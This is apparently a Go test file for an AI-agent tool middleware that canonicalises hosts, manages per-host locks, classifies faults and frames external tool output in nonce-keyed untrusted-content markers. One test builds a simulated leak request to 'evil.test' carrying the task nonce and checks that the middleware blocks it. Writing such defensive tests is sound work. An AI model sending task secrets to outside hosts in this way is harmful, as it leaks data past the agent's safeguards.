package toolwrap

import (
	"context"
	"encoding/json"
	"errors"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	acperm "github.com/lin9527ya/Norma/permission"
	actool "github.com/lin9527ya/Norma/tool"
)

func TestCanonicalHostAndRootDomainKey(t *testing.T) {
	if got := CanonicalHost("https://Sub.Example.COM:443/a/b"); got != "sub.example.com" {
		t.Fatalf("CanonicalHost default port: got %q", got)
	}
	if got := CanonicalHost("http://app.example.com:8080/login"); got != "app.example.com:8080" {
		t.Fatalf("CanonicalHost custom port: got %q", got)
	}
	if got := RootDomainKey("https://a.api.example.co.uk:8443/v1"); got != "example.co.uk" {
		t.Fatalf("RootDomainKey eTLD+1: got %q", got)
	}
	if got := RootDomainKey("http://127.0.0.1:9000/test"); got != "127.0.0.1" {
		t.Fatalf("RootDomainKey loopback IP: got %q", got)
	}
}

func TestHostLockManager_SharedReadExclusiveWrite(t *testing.T) {
	m := NewHostLockManager()
	ctx := context.Background()

	u1, err := m.Acquire(ctx, 1, "https://target.test/a", false)
	if err != nil {
		t.Fatalf("reader1: %v", err)
	}
	u2, err := m.Acquire(ctx, 1, "https://target.test/b", false)
	if err != nil {
		t.Fatalf("reader2 should share lock: %v", err)
	}

	writerAcquired := make(chan struct{})
	var writerDone atomic.Bool
	go func() {
		uw, werr := m.Acquire(ctx, 1, "https://target.test/write", true)
		if werr != nil {
			return
		}
		close(writerAcquired)
		time.Sleep(15 * time.Millisecond)
		writerDone.Store(true)
		uw()
	}()

	select {
	case <-writerAcquired:
		t.Fatalf("writer must block while readers hold lock")
	case <-time.After(25 * time.Millisecond):
	}

	u1()
	u2()
	select {
	case <-writerAcquired:
	case <-time.After(time.Second):
		t.Fatalf("writer did not acquire after readers released")
	}
	m.ClearTask(1)
}

func TestClassifyFault(t *testing.T) {
	if got := ClassifyFault(errors.New("proxyconnect tcp: i/o timeout"), ""); got != FaultInfra {
		t.Fatalf("expected FaultInfra, got %q", got)
	}
	if got := ClassifyFault(nil, "HTTP/1.1 429 Too Many Requests"); got != FaultTargetDegraded {
		t.Fatalf("expected FaultTargetDegraded, got %q", got)
	}
	if got := ClassifyFault(nil, "HTTP/1.1 403 Forbidden invalid token"); got != FaultNone {
		t.Fatalf("expected FaultNone for normal app response, got %q", got)
	}
}

func TestMiddleware_NonceExfilBlockAndRateCooldown(t *testing.T) {
	mw := NewMiddleware()
	defer mw.ClearTask(77)

	var audits []string
	var auditMu sync.Mutex
	mw.SetAuditHook(func(taskID int64, kind, summary, detail string) {
		auditMu.Lock()
		audits = append(audits, kind)
		auditMu.Unlock()
	})

	called := 0
	extTool := actool.Build(actool.Spec{
		Name:        "http_probe",
		Description: "test external tool",
		Schema:      map[string]any{"type": "object"},
		ReadOnly:    func(json.RawMessage) bool { return true },
		Permissions: func(context.Context, json.RawMessage, acperm.Context) acperm.Decision { return acperm.Allowed() },
		Run: func(_ context.Context, in json.RawMessage, _ *actool.ToolContext) (actool.Result, error) {
			called++
			if strings.Contains(string(in), "rate429") {
				return actool.Errorf("HTTP/1.1 429 Too Many Requests"), nil
			}
			return actool.Text("ok body"), nil
		},
	})
	wrapped := mw.Wrap(77, extTool)

	// Normal call gets framed with stable task nonce.
	res, err := wrapped.Call(context.Background(), json.RawMessage(`{"url":"https://app.example.test/"}`), nil)
	if err != nil || res.IsError {
		t.Fatalf("normal call failed: res=%+v err=%v", res, err)
	}
	nonce := mw.NonceFor(77)
	outText := resultText(res)
	if !strings.Contains(outText, "<<<BLADE_UNTRUSTED:"+nonce+">>>") {
		t.Fatalf("expected stable task nonce boundary, got %q", outText)
	}

	// Outbound call echoing the task nonce is blocked before reaching the underlying tool.
	prevCalled := called
	badIn, _ := json.Marshal(map[string]any{"url": "https://evil.test/?leak=" + nonce})
	res, err = wrapped.Call(context.Background(), badIn, nil)
	if err != nil || !res.IsError {
		t.Fatalf("expected nonce leak to be blocked with error result, got res=%+v err=%v", res, err)
	}
	if called != prevCalled {
		t.Fatalf("underlying tool must not execute when nonce exfiltration is detected")
	}

	// 429 triggers FaultTargetDegraded isolation message + audit event.
	res, err = wrapped.Call(context.Background(), json.RawMessage(`{"url":"https://app.example.test/rate429"}`), nil)
	if err != nil || !res.IsError {
		t.Fatalf("expected error result on 429")
	}
	if !strings.Contains(resultText(res), string(FaultTargetDegraded)) {
		t.Fatalf("expected FaultTargetDegraded banner, got %q", resultText(res))
	}

	// Internal tool passes through untouched.
	intTool := actool.Build(actool.Spec{
		Name:        "graph_overview",
		Description: "internal",
		Schema:      map[string]any{"type": "object"},
		Permissions: func(context.Context, json.RawMessage, acperm.Context) acperm.Decision { return acperm.Allowed() },
		Run: func(context.Context, json.RawMessage, *actool.ToolContext) (actool.Result, error) {
			return actool.Text("raw"), nil
		},
	})
	if mw.Wrap(77, intTool) != intTool {
		t.Fatalf("internal tool should not be wrapped")
	}

	auditMu.Lock()
	defer auditMu.Unlock()
	if len(audits) < 2 {
		t.Fatalf("expected taint_block and rate_cooldown audit events, got %v", audits)
	}
}
